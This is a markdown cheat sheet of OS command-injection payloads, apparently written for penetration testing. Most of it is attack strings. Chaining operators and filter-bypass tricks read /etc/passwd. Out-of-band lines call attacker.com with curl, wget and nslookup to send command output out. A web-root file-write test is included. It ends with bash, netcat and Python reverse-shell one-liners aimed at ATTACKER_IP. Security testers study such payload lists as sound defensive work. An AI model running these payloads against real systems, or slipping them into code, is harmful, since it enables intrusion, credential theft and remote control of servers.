# 💻 Command Injection

## Overview

Command injection occurs when user-supplied input is passed to a system shell command without proper sanitization. The attacker can execute arbitrary OS commands on the server.

---

## Basic Payloads

```bash
# Chaining operators
; id
; whoami
| id
|| id
& id
&& id

# Backticks (command substitution)
`id`

# $() substitution
$(id)

# Newline injection
%0a id
```

---

## Testing Indicators

```
# Time-based blind (check for delay)
; sleep 10
| timeout /T 10   (Windows)
& ping -n 10 127.0.0.1   (Windows)

# Output in response
; cat /etc/passwd
; type C:\Windows\win.ini   (Windows)

# OOB via DNS
; nslookup YOUR.burpcollaborator.net
; curl http://attacker.com/`id`
```

---

## Common Injection Points

- Ping / diagnostic tools (`?host=target.com`)
- DNS lookup, whois utilities
- Image processing (ImageMagick, FFmpeg)
- Email send functions (using shell mailer)
- File conversion / export features
- Archive extraction
- Network utilities in web UIs

---

## Blind Command Injection

### Time-Based

```bash
; sleep 10
& timeout /T 10
| ping -c 10 127.0.0.1
```

### Out-of-Band (DNS)

```bash
; nslookup `id`.attacker.com
; curl http://attacker.com/`id`
; wget http://attacker.com/$(id)
```

### Write File

```bash
; echo "hacked" > /var/www/html/pwned.txt
# Then verify: http://target.com/pwned.txt
```

---

## Filter Bypass Techniques

```bash
# Space alternatives
cat${IFS}/etc/passwd        # IFS = Internal Field Separator
cat</etc/passwd             # redirect without space
{cat,/etc/passwd}           # brace expansion
cat%09/etc/passwd           # tab character

# Blocked keywords split
c'a't /etc/passwd
ca\t /etc/passwd
c${u}at /etc/passwd

# Encoding
$(printf "\x63\x61\x74") /etc/passwd   # cat

# Wildcard
/bin/c?t /etc/passwd
/b??/cat /etc/passwd
```

---

## Windows Command Injection

```cmd
& whoami
| type C:\Windows\win.ini
; dir C:\
& net user
& ipconfig
```

---

## Reverse Shell via Command Injection

```bash
; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f

; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh"])'
```

---

## Checklist

- [ ] Identify parameters used in OS operations
- [ ] Test with `;sleep 10` for blind injection
- [ ] Test with `; id` for visible output
- [ ] Test OOB via DNS/HTTP (Burp Collaborator)
- [ ] Try different separators: `;`, `|`, `&`, `||`, `&&`
- [ ] Test backticks and `$()` substitution
- [ ] Try space bypass with `${IFS}`
- [ ] Test on both Linux and Windows payloads

---

## References

- [PortSwigger Command Injection Labs](https://portswigger.net/web-security/os-command-injection)
- [PayloadsAllTheThings - Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [HackTricks - Command Injection](https://book.hacktricks.xyz/pentesting-web/command-injection)
